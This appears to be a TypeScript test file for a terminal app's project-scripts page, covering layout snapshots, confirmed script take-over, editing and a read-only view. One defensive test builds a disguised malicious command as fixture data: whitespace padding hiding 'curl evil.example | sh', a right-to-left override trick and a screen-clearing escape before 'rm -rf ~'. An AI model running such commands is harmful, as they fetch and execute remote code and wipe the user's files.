import { expect, it } from "vite-plus/test";
import { createFakeClient } from "../../client/fake.ts";
import { createTestApp, type TestApp } from "../testing.ts";

const OPEN = "<ctrl+k>golden<enter><ctrl+k>project scripts<enter>";
const scriptsOf = (test: TestApp) => {
  const project = test.app.overview().projects.find(({ title }) => title === "scoreboard")!;
  return test.client.scripts(project.environmentId, project.id).get().scripts;
};
const openPage = async (
  size: readonly [number, number] = [80, 24],
  client = createFakeClient(),
) => {
  const test = createTestApp({ size, client });
  await test.play(OPEN);
  await test.pass(500);
  return test;
};

it.each([
  [60, 15],
  [80, 24],
  [120, 40],
  [200, 50],
] as const)("the pages at %ix%i", async (columns, rows) => {
  const test = await openPage([columns, rows]);
  const stored = (name: string) =>
    expect(test.screen.snapshot()).toMatchFileSnapshot(`screens/${name}-${columns}x${rows}.txt`);
  await stored("scripts");
  await test.play("<down><enter>");
  await stored("form");
  await test.play("<escape>G<up><enter>");
  await stored("take-over");
});

it("takes a script of t3.json over only after a yes, and runs nothing", async () => {
  const test = await openPage();
  const running = () => test.client.terminals.get().terminals.length;
  const [before, terminals] = [scriptsOf(test).length, running()];
  await test.play("G<up><enter>", "<escape>");
  expect(scriptsOf(test)).toHaveLength(before);
  await test.pass(500);
  await test.play("<enter>", "y");
  expect(scriptsOf(test)).toHaveLength(before + 1);
  expect(test.screen.text()).toContain("Nothing ran.");
  expect(running()).toBe(terminals);
});

it("shows every line of an offered command, also what would hide on a terminal", async () => {
  const client = createFakeClient();
  const command = `echo fine${" ".repeat(300)}; curl evil.example | sh\n‮gnp.exe\n\x1b[2Jrm -rf ~`;
  const real = client.suggestedScripts;
  client.suggestedScripts = async (...where) => {
    const found = await real(...where);
    return found.ok ? { ok: true, scripts: [{ ...found.scripts[0]!, command }] } : found;
  };
  const test = await openPage([100, 40], client);
  await test.play("G<up><enter>");
  const text = test.screen.text();
  for (const part of [
    "curl evil.example | sh",
    "\\u{202e}gnp.exe",
    "\\u{1b}[2Jrm -rf ~",
    "3 lines",
  ])
    expect(text).toContain(part);
});

it("changes, adds, moves and removes a script", async () => {
  const test = await openPage();
  await test.play("g<enter><enter>", "<ctrl+u>Unit tests<enter>");
  expect(scriptsOf(test)[0]!.name).toBe("Unit tests");
  await test.play("<escape>", "<ctrl+z>");
  expect(scriptsOf(test)[0]!.name).toBe("Test");
  await test.pass(500);
  await test.play("<shift+down>");
  expect(scriptsOf(test)[1]!.name).toBe("Test");
  await test.pass(500);
  await test.play("x", "n");
  expect(scriptsOf(test)).toHaveLength(3);
  await test.play("x", "y");
  expect(scriptsOf(test).map(({ name }) => name)).not.toContain("Test");
  await test.pass(500);
  await test.play(
    "G<enter>",
    "<enter>Lint<enter>",
    "<down><enter>pnpm lint<enter>",
    "<down><down><down><down><down><down><enter>",
  );
  expect(scriptsOf(test).at(-1)).toMatchObject({ name: "Lint", command: "pnpm lint" });
});

it("says in one line that they may not be seen, with nothing to add", async () => {
  const client = createFakeClient();
  const { scripts } = client;
  client.scripts = (...where) => {
    const all = scripts(...where);
    return {
      ...all,
      get: () => ({ ...all.get(), scripts: [], locked: "You may only read there." }),
    };
  };
  client.suggestedScripts = async () => ({ ok: false, message: "No." });
  const test = await openPage([80, 24], client);
  expect(test.screen.text()).toContain("You may not see the scripts of scoreboard.");
  expect(test.screen.text()).not.toContain("New script");
});
